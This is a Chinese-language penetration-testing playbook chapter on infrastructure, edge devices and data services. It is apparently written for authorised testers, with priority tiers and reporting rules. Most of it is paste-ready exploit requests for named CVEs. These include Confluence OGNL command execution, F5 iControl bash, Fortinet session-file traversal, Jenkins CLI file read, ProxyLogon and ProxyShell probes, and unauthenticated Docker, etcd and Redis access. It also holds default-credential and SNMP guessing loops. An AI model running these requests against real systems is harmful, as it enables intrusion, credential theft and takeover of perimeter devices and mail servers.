# 04 · 基础设施 / 边界设备 / AD 外围
解决什么问题：把「中间件、CI、边界设备、Exchange、数据面、网络设备」六类高频入口压成「一条可粘贴命令 + 期望响应 + 沦陷判断 + 影响面」，让指纹到验证只有一步。
什么时候读：recon 出 8080/8443/7001/9200/6379/443 等端口后、确认某产品版本后、需要判断「这台是不是已经被人拿过」时。

## 0 通用判定约定

| 术语 | 含义 |
|---|---|
| 指纹 | 版本可从 banner/静态资源/错误页唯一确定 |
| 可验证 | 有 pre-auth 请求能返回可区分证据 |
| 沦陷 | 已验证命令执行/文件读写/后台接管，不只是版本命中 |
| 影响面 | 该设备失守后直接可达的资产范围 |

```bash
export T="https://[目标]"; export P="[目标]"; export C="http://[collab]"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0 Safari/537.36'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "$T/"
```

## 1 中间件与 CI

### 1.1 Tomcat（AJP Ghostcat / PUT / manager）

```bash
curl -s "$T/" -o /dev/null -w '%{http_code}\n'; curl -sI "$T/docs/" | grep -i server
curl -s -o /dev/null -w '%{http_code}\n' "http://$P:8009/"                 # AJP 端口存活
curl -s -X PUT "$T/test.txt" -d 'x' -o /dev/null -w '%{http_code}\n'      # PUT 201/204 = 可写
curl -s -u tomcat:tomcat "$T/manager/html" -o /dev/null -w '%{http_code}\n'
```

| 项 | 内容 |
|---|---|
| 期望响应 | `Server: Apache-Coyote/1.1`；8009 返回 200/400 而非 connection refused；PUT 返回 201/204；manager 返回 200 |
| 沦陷判断 | PUT 后 `GET /test.txt` 返回 `x`；或 AJP 用 `nmap -p8009 --script ajp-*` 读到 `/manager` 内容；manager 默认口令进后台可部署 WAR |
| 影响面 | 同 JVM 内所有应用；AJP 可达即整机 RCE（CVE-2020-1938） |

### 1.2 WebLogic（T3 / console）

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$T/console/login/LoginForm.jsp"
printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\n\n' | timeout 8 nc -w 8 $P 7001 | head -3
curl -s -o /dev/null -w '%{http_code}\n' "$T/console/css/%252e%252e%252fconsole.portal"   # CVE-2020-14882
```

| 项 | 内容 |
|---|---|
| 期望响应 | T3 返回 `HELO:...` 与版本串；console 200；`%252e%252e%252f` 路径返回 200 且含 `Welcome` |
| 沦陷判断 | T3 可反序列化（ysoserial 回连成功）或 14882 直接进后台 |
| 影响面 | 域内全部部署应用；常与内网 DB、AD 同网段 |

### 1.3 Jenkins / GitLab / Confluence / TeamCity / Solr / ActiveMQ

```bash
curl -sI "$T/" | grep -iE 'x-jenkins|x-gitlab|confluence|teamcity'
curl -s "$T/api/json" | head -c 200                        # Jenkins 匿名读
curl -s -o /dev/null -w '%{http_code}\n' "$T/script"       # Jenkins script 控制台
curl -s -o /dev/null -w '%{http_code}\n' "$T/-/metrics"    # GitLab
curl -s -o /dev/null -w '%{http_code}\n' "$T/login.action" # Confluence
curl -s -o /dev/null -w '%{http_code}\n' "$T/app/rest/server"  # TeamCity
curl -s -o /dev/null -w '%{http_code}\n' "$T/solr/admin/cores?wt=json"
```

| 产品 | 指纹 | 验证请求 | 沦陷判断 | 影响面 |
|---|---|---|---|---|
| Jenkins | `X-Jenkins: 2.4xx` | `GET /jnlpJars/jenkins-cli.jar` + CVE-2024-23897 `java -jar jenkins-cli.jar -s $T who-am-i @/etc/passwd` | 读到文件或匿名可建 Job 执行脚本 | CI 凭据、制品库、部署密钥、生产发布链 |
| GitLab | `_gitlab_session`、`/help` 版本页 | `GET /users/sign_up` 是否开放；CVE-2021-22205 上传 DjVu | 注册后建项目打 Runner，或上传即 RCE | 全部仓库源码、CI 变量、registry |
| Confluence | `confluence-base-url` meta | CVE-2022-26134 `GET /%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.getInputStream%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29%29%29%29%7D/` | 回显 `uid=` | Wiki 内文档、SSO 令牌、内网拓扑 |
| TeamCity | `TeamCity` 页脚、`/app/rest` | CVE-2023-42793 `POST /app/rest/users/id:1/tokens/1`（无认证建 token） | 返回 token 可登录 | CI 全量凭据、部署权限 |
| Solr | `/solr/#/` 管理页 | `GET /solr/admin/cores?wt=json`；CVE-2019-17558 `params.resource.loader.enabled` + `Velocity` 模板 | 模板执行 `id` | 索引数据、同机文件系统 |
| ActiveMQ | 61616 端口 banner `ActiveMQ` | CVE-2023-46604 OpenWire 发 `ExceptionResponse` 指向恶意 XML | 类加载成功回连 | 消息队列、内部服务凭据 |

判据：任一验证请求返回「本不该匿名可见的内容」（文件内容、token、命令回显）即沦陷；仅版本号命中记「疑似」，进 nuclei 模板复核。

## 2 边界设备

```bash
# 2.1 Fortinet SSL-VPN
curl -s -o /dev/null -w '%{http_code}\n' "$T/remote/login"
curl -s -o /dev/null -w '%{http_code}\n' "$T/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"  # CVE-2018-13379
curl -s -o /dev/null -w '%{http_code}\n' -H 'Forwarded: for="[127.0.0.1]:80";by="[127.0.0.1]:80"' "$T/api/v2/cmdb/system/admin"  # CVE-2022-40684

# 2.2 Citrix ADC/Gateway
curl -s -o /dev/null -w '%{http_code}\n' "$T/vpn/../vpns/cfg/smb.conf"     # CVE-2019-19781
curl -s -o /dev/null -w '%{http_code}\n' "$T/oauth/idp/.well-known/openid-configuration"  # CVE-2023-3519 前置

# 2.3 PAN-OS GlobalProtect
curl -s -o /dev/null -w '%{http_code}\n' "$T/global-protect/login.esp"
curl -s -o /dev/null -w '%{http_code}\n' "$T/ssl-vpn/hipreport.esp"        # CVE-2024-3400 探测点

# 2.4 Ivanti Connect Secure
curl -s -o /dev/null -w '%{http_code}\n' "$T/dana-na/auth/url_default/welcome.cgi"
curl -s -o /dev/null -w '%{http_code}\n' "$T/api/v1/totp/user-backup-code/../../system/system-information"  # CVE-2023-46805+2024-21887

# 2.5 F5 BIG-IP
curl -s -o /dev/null -w '%{http_code}\n' -k "https://$P/tmui/login.jsp"
curl -s -o /dev/null -w '%{http_code}\n' -k "https://$P/mgmt/tm/util/bash" -X POST -d 'command=id'   # CVE-2020-5902/2022-1388
```

| 设备 | 指纹特征 | 判据 | 影响面 |
|---|---|---|---|
| Fortinet | `/remote/login` 200，页面含 `ftnt`、`FortiGate` | 13379 路径返回 `HTTP/1.1 200` 且 body 含 `AAAA` 开头二进制（会话文件）；40684 返回 200 且含 admin 配置 | 全部 VPN 用户会话、内网路由、防火墙策略改写 |
| Citrix | `/vpn/` 跳转，`NSC_` cookie | 19781 读 `smb.conf` 成功；3519 可写 webshell 到 `/netscaler/ns_gui/` | 虚拟桌面/内网入口、证书私钥 |
| PAN-OS | `/global-protect/` 200，`PAN` 字样 | 3400 命令注入（`SESSID` cookie 注入 `;id;`）回显 | 全网段策略、VPN 用户、威胁日志 |
| Ivanti | `/dana-na/` 路径、`DSID` cookie | 46805 绕过鉴权后 21887 命令注入 `id` 回显 | 内网 SSO、书签、缓存凭据 |
| F5 | `/tmui/` 登录页、`BIG-IP` 页脚 | 5902 路径穿越读 `/etc/passwd`；1388 `X-F5-Auth-Token` 空值绕过 | 负载均衡后端全量、iControl REST 管理权 |

判据：读到设备自身配置文件/会话文件，或命令回显即沦陷。边界设备一旦命中按 P1 处理：它直接等于内网入口。

## 3 Exchange（ProxyLogon / ProxyShell）

```bash
# 3.1 版本与角色
curl -s -o /dev/null -w '%{http_code}\n' "$T/owa/"
curl -s "$T/ecp/" -o /dev/null -w '%{http_code}\n'
curl -s "$T/autodiscover/autodiscover.xml" -o /dev/null -w '%{http_code}\n'

# 3.2 ProxyLogon 探测：autodiscover SSRF（CVE-2021-26855）
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Cookie: X-AnonResource=true; X-AnonResource-Backend=localhost/ecp/default.flt?~3;' \
  "$T/ecp/default.flt"

# 3.3 ProxyShell 探测：autodiscover 路径混淆（CVE-2021-34473/34523/31207）
curl -s -o /dev/null -w '%{http_code}\n' \
  "$T/autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3f@evil.com"

# 3.4 ViewState 反序列化（CVE-2020-0688）：先取 __VIEWSTATEGENERATOR
curl -s "$T/ecp/default.aspx" | grep -oE '__VIEWSTATEGENERATOR" value="[0-9A-F]+"' | head -1
```

| 项 | 内容 |
|---|---|
| 期望响应 | 26855：`/ecp/default.flt` 返回 500 且 body 含 `Negotiate`/`X-BEResource` 报错；34473：返回 401/200 且含 `mapi` 相关错误 |
| 沦陷判断 | 26855 可读到 `/ecp/` 内部响应（SSRF 成立）→ 配合 `ProxyLogon` 写 webshell；34473 拿到合法 `X-Rps-CAT` 后 `/powershell` 可执行命令 |
| 影响面 | 全域邮箱、AD 凭据、Exchange 服务账号（常为 Domain Admin 级） |

判据：SSRF 能读到内部页面或 PowerShell 端点返回 200 即成立，按 P1 通报——Exchange 被打穿通常等于域控。

## 4 数据面未授权

```bash
# 4.1 Redis
redis-cli -h $P -p 6379 ping; redis-cli -h $P -p 6379 info | head -5
curl -s "http://$P:6379/" | head -c 100

# 4.2 MongoDB
mongosh "mongodb://$P:27017" --quiet --eval 'db.adminCommand({listDatabases:1})'

# 4.3 Elasticsearch
curl -s "http://$P:9200/"; curl -s "http://$P:9200/_cat/indices?v" | head -10

# 4.4 Docker API
curl -s "http://$P:2375/version"; curl -s "http://$P:2375/containers/json" | head -c 300

# 4.5 Kubernetes API
curl -sk "https://$P:6443/version"; curl -sk "https://$P:6443/api/v1/pods" | head -c 300

# 4.6 etcd
curl -s "http://$P:2379/v2/keys/?recursive=true" | head -c 300
curl -s "http://$P:2379/version"

# 4.7 Spring Actuator
for e in env heapdump health mappings configprops; do printf '%-12s ' $e; \
  curl -s -o /dev/null -w '%{http_code}\n' "$T/actuator/$e"; done

# 4.8 Nacos
curl -s -o /dev/null -w '%{http_code}\n' "$T/nacos/"
curl -s -H 'User-Agent: Nacos-Server' "$T/nacos/v1/auth/users?pageNo=1&pageSize=10"   # CVE-2021-29441
```

| 服务 | 端口 | 成功响应特征 | 沦陷判断 | 影响面 |
|---|---|---|---|---|
| Redis | 6379 | `+PONG`、`# Server redis_version:` | 可写 `CONFIG SET dir`+`dbfilename` 落地 SSH key/计划任务 | 同机所有数据、可横向到内网 |
| MongoDB | 27017 | `{ ok: 1 }` 与库列表 | 无认证可读写全部库 | 业务数据、用户 PII |
| Elasticsearch | 9200 | 集群名与 `_cat/indices` 列表 | 可读索引 + `_search` 批量导出 | 日志中的凭据、PII |
| Docker API | 2375 | `/version` 返回 JSON 含 `ApiVersion` | `POST /containers/create` + `start`（挂 `/` 进容器） | 宿主机 root、全部容器 |
| K8s API | 6443 | `/version` 200 且 `/api/v1/pods` 非 403 | 匿名可读 pod → 取 secret 提权 | 集群全量、云 IAM |
| etcd | 2379 | `/version` 含 `etcdserver` | `/v2/keys` 读到集群配置与证书 | K8s 全部 secret、CA 私钥 |
| Actuator | 8080 | `/actuator/env` 200 含 `propertySources` | `heapdump` 下载后 `strings` 提密码 | 应用配置、DB/Redis 凭据 |
| Nacos | 8848 | `/nacos/` 欢迎页 | 29441 读用户表（bcrypt 哈希）→ 默认 `nacos/nacos` 登录改配置 | 微服务注册中心、配置中心全量 |

判据：能列出数据/容器/索引，或读到凭据字段即沦陷。数据面命中即 P1：无认证的 Redis/Docker/etcd 通常几分钟内被挖矿或勒索。

## 5 交换机与网络设备

```bash
# 5.1 默认口令（HTTP/HTTPS/Telnet/SSH 三路）
for c in admin:admin admin:password cisco:cisco huawei:admin h3c:admin root:root; do
  printf '%-14s ' "$c"; curl -s -o /dev/null -w '%{http_code}\n' -u "$c" "http://$P/"; done

# 5.2 SNMP 团体字
snmpwalk -v2c -c public $P 1.3.6.1.2.1.1 | head -10
snmpwalk -v2c -c private $P 1.3.6.1.2.1.1 | head -10

# 5.3 Cisco/华为/H3C 版本读取（SNMP OID）
snmpget -v2c -c public $P 1.3.6.1.2.1.1.1.0 1.3.6.1.2.1.1.5.0
snmpwalk -v2c -c public $P 1.3.6.1.4.1.9.2.1.56 | head   # Cisco IOS 版本
```

| 设备族 | 指纹 | 判据 | 影响面 |
|---|---|---|---|
| Cisco IOS | SSH banner `Cisco IOS Software` | SNMP `public` 可读 → 配 `snmp-server community` 提权或读 running-config | 全网路由/ACL，可做镜像与重定向 |
| 华为 VRP | `Huawei Versatile Routing Platform` | 默认 `admin/admin@123` 或 SNMP `public` | 核心交换、VLAN 隔离失效 |
| H3C Comware | `H3C Comware` | 同上 | 同上 |
| 通用 Web 管理 | 登录页无验证码 | 默认口令命中即进配置页 | 端口镜像、静态路由劫持 |

判据：能读到 running-config/接口表/ARP 表即沦陷。影响面按“流量可见性”算：交换机失守等于全流量可镜像。

## 6 端口 / 指纹速查

| 端口 | 常见服务 | 一键指纹 | 首验动作 |
|---|---|---|---|
| 22 | SSH | `nc -w3 $P 22` 读 banner | 版本→CVE 匹配；爆破需批准 |
| 23 | Telnet | banner `login:` | 默认口令，3 次上限 |
| 445/139 | SMB | `nmap -p445 --script smb-os-discovery` | MS17-010 / 空会话 |
| 1433 | MSSQL | `nmap -p1433 --script ms-sql-info` | `sa` 弱口令需批准 |
| 3306 | MySQL | `mysql -h $P -uroot -e 'select version()'` | 空口令/弱口令 |
| 3389 | RDP | `nmap -p3389 --script rdp-ntlm-info` | 取域信息，不爆破 |
| 5432 | PostgreSQL | `psql -h $P -U postgres -c 'select 1'` | `trust` 认证 |
| 5900 | VNC | `nmap -p5900 --script vnc-info` | 无认证直接连 |
| 6379 | Redis | `redis-cli -h $P ping` | 见 4.1 |
| 7001 | WebLogic | T3 握手四行 | 见 1.2 |
| 8009 | AJP | `nmap -p8009 --script ajp-*` | 见 1.1 |
| 8080 | Tomcat / Actuator | `curl -sI` + `/actuator/env` | 见 1.1 / 4.7 |
| 8161 | ActiveMQ 控制台 | `curl -u admin:admin` | 默认口令进后台 |
| 8848 | Nacos | `/nacos/` 欢迎页 | 见 4.8 |
| 9000 | Portainer / PHP-FPM | `curl -sI` | 未授权容器面板 / CVE-2019-11043 |
| 9090 | Prometheus | `/api/v1/targets` | 未授权读全部 target |
| 9200 | Elasticsearch | `_cat/indices` | 见 4.3 |
| 11211 | Memcached | `printf 'stats\r\n' \| nc $P 11211` | 未授权 + 反射放大 |
| 15672 | RabbitMQ | 管理页 | `guest/guest` 仅本机可登 |
| 2375/2376 | Docker API | `/version` | 见 4.4 |
| 2379 | etcd | `/version` | 见 4.6 |
| 27017 | MongoDB | `mongosh` 列库 | 见 4.2 |
| 6443 | K8s API | `/version` | 见 4.5 |

## 7 暴露面优先级排序表

| 优先级 | 入口 | 判定条件 | 处置节奏 |
|---|---|---|---|
| P0 | 边界设备（Fortinet/Citrix/PAN-OS/Ivanti/F5） | 任一 pre-auth 验证命中 | 立即停手 + 15 分钟 P1 通报 |
| P0 | Exchange ProxyLogon/ProxyShell | SSRF 或 PowerShell 200 | 立即通报，按域控级风险处理 |
| P0 | 无认证 Docker 2375 / K8s 6443 / etcd 2379 | 可列容器或 secret | 立即通报，避免被第三方抢占 |
| P0 | 无认证 Redis 6379 | `+PONG` 且可 `CONFIG` | 立即通报，勿写 key（防覆盖业务数据） |
| P1 | WebLogic T3 / Tomcat AJP | 反序列化回连或 AJP 可读 | 当日通报，优先验证 RCE |
| P1 | Jenkins / TeamCity / GitLab / Confluence | 匿名可读或 token 可建 | 当日通报，重点在凭据影响面 |
| P1 | Spring Actuator heapdump | 200 且体积 >1MB | 当日通报，`strings` 提凭据 |
| P1 | Nacos 未授权 | 用户表可读 | 当日通报，改配置可打全微服务 |
| P2 | Solr / ActiveMQ / MongoDB / ES | 未授权可读 | 48 小时内，先量化数据量 |
| P2 | 交换机/路由器默认口令与 SNMP | 读到 running-config | 48 小时内，评估流量面 |
| P3 | 中间件版本命中但无验证 | 仅 banner/版本 | 进报告，按 CVE 修复建议交付 |

## 8 判据与常见坑

| 类别 | 成立判据 | 伪阳性 |
|---|---|---|
| 中间件 | 匿名读到文件/token/命令回显 | 版本号命中但补丁已打 |
| 边界设备 | 读到设备自身配置文件 | 登录页 200 而已 |
| Exchange | SSRF 读到内部页或 PowerShell 200 | 仅 `/owa/` 200 |
| 数据面 | 可列数据/容器/索引 | 端口开放但需认证（401/403） |
| 网络设备 | 读到 running-config | SNMP 超时或团体字错误 |

常见坑：

1. 只看版本号就写「存在 CVE」：版本可被反向代理改写，必须有验证请求证据。
2. 打边界设备用 `-T4` 全端口：SSL-VPN 管理面容易被打挂，固定 `-T2`。
3. Fortinet 13379 请求被 WAF 拦：URL 里 `../` 层数与斜杠数量要按公开 PoC 精确复制。
4. WebLogic T3 握手只发 `t3`：必须带 `AS/HL/MS` 三行，否则服务端直接断。
5. Jenkins CLI 读文件忘了 `@`：`@/etc/passwd` 是文件参数语法，漏了只回显字面量。
6. Exchange 探测把 `X-AnonResource-Backend` 指向外网：会变成打自己，指向 `localhost`。
7. Redis 直接 `FLUSHALL` 或写 key：覆盖业务数据，先 `INFO`+`CONFIG GET dir` 只读确认。
8. Docker API 直接 run 容器挂 `/`：会改宿主状态，先用 `/containers/json` 证明可读。
9. etcd 用 v3 语法打 v2 端口：`/v2/keys` 与 `/v3/kv/range` 返回不同，先 `/version`。
10. Actuator 只看 `/actuator` 索引：很多站只暴露 `env`/`heapdump` 单点，逐个试。
11. Nacos 不带 `User-Agent: Nacos-Server`：29441 的鉴权绕过依赖该 UA，漏了返回 403。
12. 默认口令爆破不控速：网络设备普遍 3 次锁定甚至直接封管理 IP。
